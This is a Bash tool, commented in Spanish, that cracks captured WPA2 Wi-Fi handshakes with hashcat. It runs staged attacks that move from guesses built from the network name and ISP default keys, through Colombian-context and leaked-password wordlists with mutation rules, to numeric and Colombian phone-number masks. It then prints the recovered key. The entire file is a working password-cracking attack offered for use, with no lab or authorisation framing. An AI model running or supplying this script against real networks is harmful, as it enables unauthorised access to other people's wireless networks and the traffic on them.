#!/usr/bin/env bash
# =============================================================================
#  crackear-pro <archivo.hc22000> [--full]
# =============================================================================
#  Crackeo WPA2 por ETAPAS, de lo más probable a lo más caro, en tu GPU:
#    1) candidatos del NOMBRE de la red + defaults de ISP
#    2) wordlist con contexto COLOMBIANO
#    3) listas generales buenas (WPA probable, darkweb, top1M)
#    4) base colombiana/rockyou + REGLAS (best66)
#    5) rockyou completa
#    6) MÁSCARAS: 8 dígitos (y con --full: teléfono 3XXXXXXXXX y rockyou+dive)
#  Se detiene apenas encuentra la clave. Metodología > fuerza bruta ciega.
# =============================================================================
set -u
H="${1:?Uso: crackear-pro <archivo.hc22000> [--full]}"
FULL=0; [ "${2:-}" = "--full" ] && FULL=1
WL="$HOME/wordlists"; R="$WL/rules"
POT="$HOME/wifi-capturas/hashcat.potfile"
mkdir -p "$HOME/wifi-capturas"
HC=(hashcat -m 22000 -d 1 -w 3 --potfile-path "$POT" --status --status-timer=10)

G='\033[1;32m'; Y='\033[1;33m'; C='\033[1;36m'; N='\033[0m'
crackeada(){ hashcat -m 22000 --potfile-path "$POT" --show "$H" 2>/dev/null | grep -q ':'; }
final(){ echo -e "\n${G}================= RESULTADO =================${N}"
         hashcat -m 22000 --potfile-path "$POT" --show "$H" 2>/dev/null; exit 0; }
etapa(){ echo -e "\n${C}>>> ETAPA $1: $2${N}"; }

[ -f "$H" ] || { echo "No existe $H"; exit 1; }
crackeada && { echo -e "${G}Ya estaba crackeada:${N}"; final; }

# --- Candidatos derivados del NOMBRE DE LA RED (ESSID del propio hash) -------
ESSID=$(python3 -c "import sys;print(bytes.fromhex(sys.argv[1]).decode('utf-8','ignore'))" "$(cut -d'*' -f6 "$H" 2>/dev/null | head -1)" 2>/dev/null)
TMPW="$(mktemp)"
if [ -n "$ESSID" ]; then
  e=$(echo "$ESSID" | tr '[:upper:]' '[:lower:]')
  for suf in "" 123 1234 12345 123456 2024 2025 2026 wifi clave "" ; do echo "${e}${suf}"; echo "${e^}${suf}"; done
  echo "${e}${e}"; echo "wifi${e}"; echo "${e}.2024"; echo "${e}.2025"
fi > "$TMPW"
echo -e "${Y}[i] Red objetivo (ESSID): ${ESSID:-?}${N}"

# --- ETAPA 1: nombre de red + defaults ISP ----------------------------------
etapa 1 "nombre de la red + claves por defecto de ISP"
"${HC[@]}" "$H" "$TMPW" 2>/dev/null; crackeada && final
[ -f "$WL/isp-defaults.txt" ] && { "${HC[@]}" "$H" "$WL/isp-defaults.txt" 2>/dev/null; crackeada && final; }

# --- ETAPA 2: contexto colombiano -------------------------------------------
etapa 2 "wordlist con contexto colombiano"
[ -f "$WL/colombia.txt" ] && { "${HC[@]}" "$H" "$WL/colombia.txt" 2>/dev/null; crackeada && final; }

# --- ETAPA 3: listas generales buenas ---------------------------------------
etapa 3 "listas generales (WPA probable, darkweb, top1M)"
for L in wpa-probable.txt darkweb-top10k.txt top1M.txt; do
  [ -f "$WL/$L" ] && { "${HC[@]}" "$H" "$WL/$L" 2>/dev/null; crackeada && final; }
done

# --- ETAPA 4: base + REGLAS (mutaciones inteligentes) -----------------------
etapa 4 "base colombiana + reglas best66 (mutaciones)"
[ -f "$WL/colombia-base.txt" ] && [ -f "$R/best66.rule" ] && {
  "${HC[@]}" "$H" "$WL/colombia-base.txt" -r "$R/best66.rule" 2>/dev/null; crackeada && final; }

# --- ETAPA 5: rockyou completa ----------------------------------------------
etapa 5 "rockyou completa"
[ -f "$WL/rockyou.txt" ] && { "${HC[@]}" "$H" "$WL/rockyou.txt" 2>/dev/null; crackeada && final; }

# --- ETAPA 6: máscaras numéricas --------------------------------------------
etapa 6 "máscara 8 dígitos (defaults numéricos de router)"
"${HC[@]}" -a 3 "$H" '?d?d?d?d?d?d?d?d' 2>/dev/null; crackeada && final

if [ "$FULL" = 1 ]; then
  etapa "6b" "teléfono colombiano 3XXXXXXXXX (10 dígitos) — largo"
  "${HC[@]}" -a 3 "$H" '3?d?d?d?d?d?d?d?d?d' 2>/dev/null; crackeada && final
  etapa "6c" "rockyou + reglas dive (muy largo)"
  "${HC[@]}" "$H" "$WL/rockyou.txt" -r "$R/dive.rule" 2>/dev/null; crackeada && final
fi

rm -f "$TMPW"
echo -e "\n${Y}[!] No se encontró la clave con estas etapas.${N}"
echo -e "    Prueba:  crackear-pro $H --full   (añade teléfono 10 díg. y rockyou+dive, tardan más)"
